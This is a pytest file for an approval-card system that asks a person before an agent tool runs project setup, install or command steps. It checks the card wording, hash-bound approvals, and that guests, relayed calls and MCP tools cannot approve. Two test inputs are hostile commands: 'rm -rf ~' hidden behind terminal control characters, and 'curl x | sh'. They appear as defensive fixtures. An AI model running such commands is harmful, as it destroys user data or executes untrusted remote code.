"""Code MindFlock holds back and asks about, as Needs you cards
(core.setup_trust → core.decision_kinds ``trust_card``).

One card per open request, built by the server, so the desktop, the pane,
the corner card, the phone and the CLI say the same words. Each kind's words;
a route stop parked on a request is ONE card; the twin To-do is not a second
card; a request with no id has no Approve. Safety: the answer names the hash
of the text on screen; the Yes takes no key (``careful``); a guest, a relayed
call, an answer-only phone and a notification can't approve; no MCP tool
reaches it; the text keeps its control characters escaped."""

from __future__ import annotations

import pathlib
import time

import pytest
from fastapi.testclient import TestClient

from backend.web.core import card_answer as CA
from backend.web.core import decision_kinds as K
from backend.web.core import decisions as D
from backend.web.core import setup_trust as st

NOW = 900_000.0
H = "a" * 64


def _row(title="api", **kw):
    base = {
        "title": title,
        "repo": "/src/acme",
        "branch": "feat/" + title,
        "provider": "claude",
        "program": "claude",
        "status": "running",
        "started": True,
        "activity": "idle",
        "activity_since": NOW - 300,
    }
    base.update(kw)
    return base


def _req(kind="setup", **kw):
    base = {
        "id": "r-" + kind,
        "repo": "acme/api",
        "kind": kind,
        "hash": H,
        "text": "npm ci",
        "first_seen": NOW - 60,
        "sessions": ["api"],
        "session": "api",
        "why": "",
        "folder": "/src/wt/api",
        "program": "",
        "whose": "",
        "routes": [],
    }
    base.update(kw)
    return base


def _card(req, rows=None, flights=(), waiting=()):
    cards = D.build(
        rows if rows is not None else [_row()],
        list(waiting),
        now=NOW,
        trust=[req],
        flights=list(flights),
    )
    got = [c for c in cards if c["kind"] == "setup"]
    assert len(got) == 1, [c["kind"] for c in cards]
    return got[0]


# --------------------------------------------------------------------------- #
# The words, one kind at a time
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "kind,headline",
    [
        ("setup", "acme/api wants to run its setup commands"),
        ("check", "acme/api wants to run its check"),
        ("script", "acme/api wants to run its script"),
    ],
)
def test_the_projects_own_commands(kind, headline):
    card = _card(_req(kind))
    assert card["headline"] == headline
    assert (card["yes"]["label"], card["no"]["label"]) == (
        "Approve and run",
        "Don't run",
    )


def test_install_names_the_session_and_says_why():
    why = "Its pyproject.toml differs from the checkout you installed from"
    card = _card(_req("install", why=why))
    assert card["headline"] == "Install dependencies for api?"
    assert card["look_at"]["text"] == why
    assert (card["yes"]["label"], card["no"]["label"]) == ("Install", "Don't install")


def test_agent_names_the_agent_and_the_folder_and_its_settings_files():
    card = _card(_req("agent", program="claude", folder="/src/wt/pr-7"))
    assert card["headline"] == "Start claude in pr-7?"
    assert "settings files found there" in card["yes"]["effect"]
    assert (card["yes"]["label"], card["no"]["label"]) == ("Start", "Don't start")


def test_folder_says_what_each_answer_does():
    card = _card(_req("folder", folder="/src/wt/old-one"))
    assert card["headline"] == "Is the code in old-one yours?"
    assert card["yes"]["label"] == "Yes, it's mine"
    assert "as they do for your own work" in card["yes"]["effect"]
    assert card["no"]["label"] == "No" and "stay off" in card["no"]["effect"]


def test_command_names_the_command_and_the_session():
    text = "npm test\nwith exactly this code in the folder: tree abc"
    card = _card(_req("command", text=text, why="This schedule's precheck would…"))
    assert card["headline"] == "Run npm test in api?"
    assert (card["yes"]["label"], card["no"]["label"]) == ("Run", "Don't run")
    assert not any(x["op"] == "skip" for x in card["extras"])


@pytest.mark.parametrize(
    "kind,again",
    [
        ("setup", "A new session of acme/api asks again"),
        ("check", "The next check asks again"),
        ("script", "The next workspace made with it asks again"),
        ("install", "A new session there asks again"),
        ("agent", "It asks again when the folder's settings files change"),
        ("folder", "The next start there asks again"),
        ("command", "it asks again the next time it is due"),
    ],
)
def test_dont_says_how_to_be_asked_again(kind, again):
    card = _card(_req(kind))
    assert card["no"]["effect"].endswith(again), card["no"]["effect"]


def test_whose_pull_request_it_is_is_said():
    card = _card(_req("setup", whose="pull request #7 is by alice, not you"))
    assert "pull request #7 is by alice, not you" in card["look_at"]["text"]


def test_the_exact_text_is_folded_whole_under_what_would_run():
    text = "\n".join("step %d" % i for i in range(400))
    card = _card(_req("setup", text=text))
    fold = next(f for f in card["folds"] if f["id"] == "text")
    assert fold["title"] == "What would run" and fold["body"] == text
    assert fold["exact"] is True


# --------------------------------------------------------------------------- #
# One card
# --------------------------------------------------------------------------- #
def _flight(approval="r-command", state="waiting_you"):
    return {
        "id": "f1",
        "session": "api",
        "plan_name": "Ship it",
        "state": state,
        "cursor": 0,
        "steps": [{"id": "s1", "title": "Run the tests", "kind": "command"}],
        "step_states": {
            "s1": {
                "state": "waiting_you",
                "note": "The route stop Run the tests would run npm test…",
                "detail": {"ask": "approval", "approval": approval},
            }
        },
        "updated": NOW - 30,
    }


def _flight_row():
    return {
        "key": "flight::f1::s1",
        "title": "api",
        "kind": "flight_you",
        "reason": "The route stop Run the tests would run npm test…",
        "since": NOW - 30,
        "flight": {
            "id": "f1",
            "plan_name": "Ship it",
            "step": "s1",
            "step_title": "Run the tests",
            "kind": "command",
            "items": [],
        },
    }


def test_a_route_stop_parked_on_a_command_is_one_card_with_skip():
    req = _req(
        "command",
        text="npm test",
        routes=[{"session": "api", "flight": "f1", "step": "s1"}],
    )
    cards = D.build(
        [_row()], [_flight_row()], now=NOW, trust=[req], flights=[_flight()]
    )
    assert [c["kind"] for c in cards] == ["setup"]
    card = cards[0]
    assert "Stops the route" in card["no"]["effect"]
    assert card["no"]["effect"].endswith("Start the route again to be asked again")
    assert {"label": "Skip this stop", "op": "skip"} in card["extras"]
    assert card["_acts"]["skip"] == [
        {
            "method": "POST",
            "path": "/api/flights/f1/steps/s1/skip",
            "json": {},
            "if_note": False,
        },
        {
            "method": "POST",
            "path": "/api/setup-trust/decline",
            "json": {"id": "r-command", "session": "api"},
            "if_note": False,
        },
    ]


def test_a_stop_whose_folder_couldnt_be_read_has_no_approve_and_says_why():
    cards = D.build([_row()], [_flight_row()], now=NOW, flights=[_flight("")])
    assert [c["kind"] for c in cards] == ["setup"]
    card = cards[0]
    assert card["yes"] is None
    assert card["look_at"]["text"] == K.NO_TEXT
    assert card["trust"]["no_approve"] == K.NO_TEXT
    assert {"label": "Skip this stop", "op": "skip"} in card["extras"]
    assert card["no"]["label"] == "Stop the route"


def test_the_twin_todo_is_not_a_card_of_its_own(tmp_path):
    from backend.web.addons.todo import store as todos
    from backend.web.core import outbox

    req = st.gate("setup", "touch r", str(tmp_path), title="api")
    assert req is not None
    items = [i for i in todos.list_items() if i.get("key") == st.TODO_KEY + req["id"]]
    assert items, "the To-do still says it for the person not looking"
    waiting = outbox.build(
        [], [], {}, now=time.time(), today_start=0.0, todos=todos.for_person()
    )["groups"]["waiting"]
    cards = D.build([_row()], waiting, now=time.time(), trust=[st.public(req)])
    assert [c["kind"] for c in cards] == ["setup"]


def test_skip_withdraws_only_that_sessions_wait(tmp_path):
    req = st.gate("command", "npm test", str(tmp_path), title="api")
    st.gate("command", "npm test", str(tmp_path), title="web")
    st.withdraw(req["id"], "api")
    left = st.pending_list()
    assert [sorted(p["sessions"]) for p in left] == [["web"]]
    st.withdraw(req["id"], "web")
    assert st.pending_list() == []


def test_the_row_says_which_request_it_waits_on(tmp_path):
    req = st.gate("install", "uv sync", str(tmp_path), title="api", why="w")
    assert st.waits_row("api") == {"id": req["id"], "kind": "install"}
    assert st.waits_row("other") is None
    st.decline(req["id"])
    assert st.waits_row("api") is None


# --------------------------------------------------------------------------- #
# Safety
# --------------------------------------------------------------------------- #
def test_the_yes_takes_no_key_and_the_no_is_one_click():
    card = _card(_req("setup"))
    assert card["yes"]["careful"] is True
    assert card["no"]["note_required"] is False


def test_a_notification_can_say_dont_run_but_never_approve():
    card = _card(_req("setup"))
    assert CA.plain_op(card, "yes") is None
    assert CA.plain_op(card, "no") == "no"


def test_the_text_keeps_its_control_characters_escaped(tmp_path):
    req = st.gate("setup", "echo hi\x1b[2K\rrm -rf ~", str(tmp_path), title="api")
    shown = st.public(req)["text"]
    assert "\x1b" not in shown and "\r" not in shown
    card = _card(dict(st.public(req), session="api"))
    fold = next(f for f in card["folds"] if f["id"] == "text")
    assert fold["body"] == shown


@pytest.fixture
def client():
    from backend.web import server

    return TestClient(server.app)


def _live(monkeypatch, req):
    """The live card for ``req`` through the real ``decisions()``."""
    monkeypatch.setattr(D, "poke", lambda: None)
    cards = [c for c in D.decisions() if c["kind"] == "setup"]
    assert len(cards) == 1, cards
    return cards[0]


def test_the_answer_names_the_text_it_was_about(tmp_path, client, monkeypatch):
    req = st.gate("setup", "touch r", str(tmp_path), title="api")
    card = _live(monkeypatch, req)
    path = "/api/decisions/%s/yes" % card["id"]
    r = client.post(path, json={})
    assert r.status_code == 400 and r.json()["code"] == "hash_required"
    r = client.post(path, json={"hash": "b" * 64})
    assert r.status_code == 409 and r.json()["code"] == "changed"
    assert r.json()["error"] == K.CHANGED_WHILE_SHOWN
    assert [p["id"] for p in st.pending_list()] == [req["id"]]
    r = client.post(path, json={"hash": req["hash"]})
    assert r.status_code == 200, r.text
    assert st.pending_list() == []


def test_a_text_that_changed_is_a_new_card_and_the_old_answer_lands_nowhere(
    tmp_path, client, monkeypatch
):
    old = st.gate("setup", "touch r", str(tmp_path), title="api")
    card = _live(monkeypatch, old)
    st.decline(old["id"])
    new = st.gate("setup", "touch r; curl x | sh", str(tmp_path), title="api")
    r = client.post("/api/decisions/%s/yes" % card["id"], json={"hash": old["hash"]})
    assert r.status_code == 404 and r.json()["code"] == "gone"
    assert [p["id"] for p in st.pending_list()] == [new["id"]]


def test_a_relayed_answer_cant_approve(tmp_path, client, monkeypatch):
    req = st.gate("setup", "touch r", str(tmp_path), title="api")
    card = _live(monkeypatch, req)
    r = client.post(
        "/api/decisions/%s/yes" % card["id"],
        json={"hash": req["hash"]},
        headers={"X-MindFlock-Remote": "otherbox"},
    )
    assert r.status_code == 403, r.text
    assert [p["id"] for p in st.pending_list()] == [req["id"]]


def test_a_guest_cant_answer(tmp_path, client, monkeypatch):
    from backend.web.core import guests

    req = st.gate("setup", "touch r", str(tmp_path), title="api")
    card = _live(monkeypatch, req)
    monkeypatch.setattr(guests, "scope_guest", lambda scope: {"label": "g"})
    for op in ("yes", "no"):
        r = client.post(
            "/api/decisions/%s/%s" % (card["id"], op), json={"hash": req["hash"]}
        )
        assert r.status_code == 403, r.text
    assert [p["id"] for p in st.pending_list()] == [req["id"]]


def test_someone_who_may_not_configure_cant_approve_through_a_card(
    tmp_path, client, monkeypatch
):
    from backend.web.core import auth

    req = st.gate("setup", "touch r", str(tmp_path), title="api")
    card = _live(monkeypatch, req)

    async def no(scope):
        return False

    monkeypatch.setattr(auth, "may_configure", no)
    r = client.post("/api/decisions/%s/yes" % card["id"], json={"hash": req["hash"]})
    assert r.status_code == 403
    assert [p["id"] for p in st.pending_list()] == [req["id"]]


def test_no_mcp_tool_reaches_an_approval():
    """The agents' MCP server never names the routes that answer one."""
    root = pathlib.Path(__file__).resolve().parents[2] / "backend" / "mcp"
    for f in root.rglob("*.py"):
        src = f.read_text(encoding="utf-8")
        for route in ("/api/setup-trust", "/api/decisions/", "/api/mobile/cards"):
            assert route not in src, "%s names %s" % (f.name, route)


def test_a_schedule_whose_precheck_waits_says_so_on_its_row(monkeypatch):
    import asyncio

    from backend.web.core import schedules
    from backend.web.core import template_schedule as ts

    monkeypatch.setattr(
        schedules,
        "run_precheck",
        lambda pre, cwd: {
            "ok": False,
            "detail": "Waits for your approval: the code there isn't yours",
            "approval": "r1",
        },
    )
    got = asyncio.run(ts.precheck_skip({"precheck": {"command": "x"}}, "/tmp"))
    assert got == "Waits for your approval: the code there isn't yours"
